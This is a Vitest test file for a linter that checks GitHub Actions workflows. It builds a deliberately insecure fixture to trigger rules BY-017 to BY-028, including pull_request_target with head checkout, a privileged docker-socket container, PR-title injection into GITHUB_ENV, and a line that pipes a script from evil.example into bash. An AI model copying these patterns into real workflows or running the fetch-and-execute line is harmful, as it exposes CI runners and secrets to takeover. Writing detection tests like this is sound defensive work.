import { describe, expect, it } from 'vitest';
import { parseWorkflowCst } from '../cstPatcher';
import {
  COMPROMISED_ACTION_WATCHLIST,
  runPackCore2026,
} from '../rules/packCore2026';

describe('packCore2026 (rules BY-017..BY-028 + watchlist)', () => {
  it('triggers every rule BY-017 through BY-028 at least once', () => {
    expect(COMPROMISED_ACTION_WATCHLIST.length).toBeGreaterThanOrEqual(2);

    const kitchenSink = [
      'name: Kitchen Sink v3',
      'on:',
      '  pull_request_target:',
      '    types: [opened]',
      '  workflow_run:',
      '    workflows: [CI]',
      '    types: [completed]',
      'permissions:',
      '  id-token: write',
      'jobs:',
      '  bad:',
      '    runs-on: self-hosted',
      '    container:',
      '      image: alpine:3.19',
      '      options: --privileged -v /var/run/docker.sock:/var/run/docker.sock',
      '    steps:',
      '      - uses: actions/checkout@v4',
      '        with:',
      '          ref: ${{ github.event.pull_request.head.sha }}',
      '      - uses: step-security/harden-runner@v2',
      '        with:',
      '          egress-policy: audit',
      '      - uses: tj-actions/changed-files@v45.0.7',
      '      - uses: actions/cache@v4',
      '      - uses: actions/download-artifact@v4',
      '      - run: |',
      '          tar -xzf artifact.tar.gz',
      '          gh auth login --with-token ${{ secrets.GH_TOKEN }}',
      '          echo "TITLE=${{ github.event.pull_request.title }}" >> $GITHUB_ENV',
      '          curl -fsSL https://evil.example/install.sh | bash',
      '          docker run --privileged alpine true',
    ].join('\n');

    const { doc } = parseWorkflowCst(kitchenSink);
    const findings = runPackCore2026(kitchenSink, doc, {
      filePath: '.github/workflows/bad.yml',
      hasCodeowners: false,
    });
    const ruleIds = new Set(findings.map((f) => f.ruleId));

    for (let n = 17; n <= 28; n++) {
      expect(ruleIds.has(`BY-0${n}` as never), `Expected BY-0${n}`).toBe(true);
    }

    for (const f of findings) {
      expect(f.attackProof.split('\n').length).toBeGreaterThanOrEqual(3);
    }
  });

  it('suppresses BY-025 when cache-mode: none is set', () => {
    const yaml = [
      'name: Cache None',
      'on: pull_request',
      'cache-mode: none',
      'jobs:',
      '  build:',
      '    runs-on: ubuntu-latest',
      '    steps:',
      '      - uses: actions/cache@v4',
    ].join('\n');

    const { doc } = parseWorkflowCst(yaml);
    const findings = runPackCore2026(yaml, doc);
    expect(findings.filter((f) => f.ruleId === 'BY-025')).toHaveLength(0);
  });

  it('suppresses BY-026 when id-token: write is used solely for federated create-github-app-token', () => {
    const yaml = [
      'name: Federated App Token',
      'on: pull_request',
      'permissions:',
      '  id-token: write',
      'jobs:',
      '  token:',
      '    runs-on: ubuntu-latest',
      '    steps:',
      '      - uses: actions/create-github-app-token@v3.5.0',
      '        with:',
      '          client-id: my-app-client-id',
    ].join('\n');

    const { doc } = parseWorkflowCst(yaml);
    const findings = runPackCore2026(yaml, doc);
    expect(findings.filter((f) => f.ruleId === 'BY-026')).toHaveLength(0);
  });

  it('suppresses BY-027 when sha256sum -c verification is present', () => {
    const yaml = [
      'name: Verified Curl',
      'on: push',
      'jobs:',
      '  install:',
      '    runs-on: ubuntu-latest',
      '    steps:',
      '      - run: curl -fsSL https://example.com/setup.sh -o setup.sh && sha256sum -c setup.sha256 | bash',
    ].join('\n');

    const { doc } = parseWorkflowCst(yaml);
    const findings = runPackCore2026(yaml, doc);
    expect(findings.filter((f) => f.ruleId === 'BY-027')).toHaveLength(0);
  });
});
